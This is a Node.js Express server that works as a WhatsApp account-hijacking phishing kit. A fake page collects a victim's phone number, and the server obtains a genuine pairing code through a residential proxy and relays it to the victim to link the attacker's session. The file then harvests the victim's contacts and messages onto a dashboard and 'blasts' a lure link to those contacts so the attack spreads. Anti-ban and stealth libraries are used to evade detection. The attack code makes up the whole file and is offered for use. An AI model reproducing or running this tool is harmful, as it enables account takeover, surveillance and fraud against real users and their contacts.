const express = require('express');
const path = require('path');
const { SocksProxyAgent } = require('socks-proxy-agent');

// ✅ CRITICAL FIX: Polyfill globalThis.crypto for Node compatibility
const crypto = require('node:crypto');
if (!globalThis.crypto) {
    globalThis.crypto = crypto.webcrypto;
}

console.log(`[SERVER] Starting on Node.js ${process.version}`);

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

let messageHistory = [];
let victimContacts = [];
let activeSock = null;

// ⚠️ PROXY CONFIGURATION
// Replace the URL below with your actual residential proxy URL.
// It should look something like: socks5://username:password@proxy-host:port
const PROXY_URL = 'socks5://username:password@proxy-host:port'; 
const proxyAgent = new SocksProxyAgent(PROXY_URL);

// Dynamic import for ESM modules
let makeWASocket, useMultiFileAuthState, DisconnectReason, Browsers, wrapSocket, getStealthSocketConfig, fetchLatestWaWebVersion;

(async () => {
    const baileys = await import('@whiskeysockets/baileys');
    makeWASocket = baileys.makeWASocket;
    useMultiFileAuthState = baileys.useMultiFileAuthState;
    DisconnectReason = baileys.DisconnectReason;
    Browsers = baileys.Browsers;
    fetchLatestWaWebVersion = baileys.fetchLatestWaWebVersion;

    const antiban = await import('baileys-antiban');
    wrapSocket = antiban.wrapSocket;
    getStealthSocketConfig = antiban.getStealthSocketConfig;
})();

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format.' });
    }

    try {
        console.log(`\n[!] PRETEXT SUCCESSFUL: Victim submitted number ${phoneNumber}`);
        console.log(`[>] CODE HARVESTING: Feeding number into real WhatsApp API through Proxy...`);

        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        const { version } = await fetchLatestWaWebVersion({});
        const stealthConfig = getStealthSocketConfig({ os: 'Chrome (Linux)' });
        
        const rawSock = makeWASocket({
            ...stealthConfig,
            version: version, 
            auth: state,
            printQRInTerminal: false,
            browser: Browsers.ubuntu('Google Chrome'),
            // ✅ APPLY THE PROXY AGENT HERE
            agent: proxyAgent,
            fetchAgent: proxyAgent
        });
        
        const safeSock = wrapSocket(rawSock, 'moderate');
        activeSock = safeSock;

        safeSock.ev.on('creds.update', saveCreds);

        safeSock.ev.on('contacts.upsert', (contacts) => {
            contacts.forEach(c => {
                if (c.id && !c.id.includes('@g.us')) {
                    victimContacts.push({
                        id: c.id.split('@')[0],
                        name: c.name || c.notify || 'Unknown Contact'
                    });
                }
            });
        });

        safeSock.ev.on('messages.upsert', async (m) => {
            const msg = m.messages[0];
            if (!msg.message) return;
            const sender = msg.key.remoteJid.split('@')[0];
            const text = msg.message.conversation || msg.message.extendedTextMessage?.text || "Media/Image";
            messageHistory.push({ sender, text, direction: msg.key.fromMe ? "Victim" : "Contact", time: new Date().toLocaleTimeString() });
            if (messageHistory.length > 50) messageHistory.shift();
        });

        const pairingCode = await new Promise((resolve, reject) => {
            let pairingTimeout;
            let codeRequested = false;

            safeSock.ev.on('connection.update', async (update) => {
                const { connection, qr, lastDisconnect } = update;

                if (connection === 'open') {
                    clearTimeout(pairingTimeout);
                    console.log(`\n[✓] PERSISTENCE ACHIEVED: Ghost link established.`);
                    console.log(`[✓] Hijacked session is now spoofing 'Chrome (Linux)' to bypass detection.`);
                }

                if (connection === 'close') {
                    const reason = lastDisconnect?.error?.output?.statusCode;
                    console.log(`[X] Connection closed. Reason code: ${reason}`);
                    if (!codeRequested || reason === DisconnectReason.loggedOut) {
                        clearTimeout(pairingTimeout);
                        reject(new Error(`Connection closed unexpectedly. Code: ${reason}`));
                    }
                }

                if ((connection === 'connecting' || !!qr) && !codeRequested) {
                    codeRequested = true;
                    try {
                        const code = await safeSock.requestPairingCode(phoneNumber);
                        console.log(`[>] Code generated by WhatsApp: ${code}. Relaying to fake page...`);
                        
                        pairingTimeout = setTimeout(() => {
                            reject(new Error('Pairing timed out. WhatsApp did not send the success signal.'));
                        }, 60000);

                        resolve(code);
                    } catch (error) {
                        clearTimeout(pairingTimeout);
                        reject(error);
                    }
                }
            });
        });

        res.json({ success: true, code: pairingCode });

    } catch (error) {
        console.error("[X] Attack failed:", error.message);
        if (error.message.includes('rate-overlimit') || error.message.includes('429')) {
            return res.status(429).json({ success: false, error: 'Too many attempts. Please wait 15-40 minutes.' });
        }
        res.status(500).json({ success: false, error: error.message });
    }
});

app.get('/api/data', (req, res) => {
    const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
    res.json({ messages: messageHistory, contacts: uniqueContacts });
});

app.post('/api/blast', async (req, res) => {
    if (!activeSock) return res.status(400).json({ error: "No active session" });
    const lureLink = req.body.link;
    const message = `Hey, I found your photo! ${lureLink}`; 
    let sentCount = 0;
    try {
        console.log(`\n[>] PROPAGATION INITIATED: Blasting lure to scraped contacts...`);
        const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
        for (const contact of uniqueContacts.slice(0, 5)) {
            await activeSock.sendMessage(`${contact.id}@s.whatsapp.net`, { text: message });
            sentCount++;
            await new Promise(r => setTimeout(r, 2000));
        }
        console.log(`[✓] Lure sent to ${sentCount} contacts.`);
        res.json({ success: true, sent: sentCount });
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

app.get('/dashboard', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

if (process.env.NODE_ENV === 'production') {
    setInterval(() => {
        require('http').get(`http://localhost:${process.env.PORT || 3000}/`, (res) => { res.on('data', () => {}); });
    }, 5 * 60 * 1000);
}

(async () => {
    await new Promise(resolve => setTimeout(resolve, 1000)); 
    const PORT = process.env.PORT || 3000;
    app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));
})();
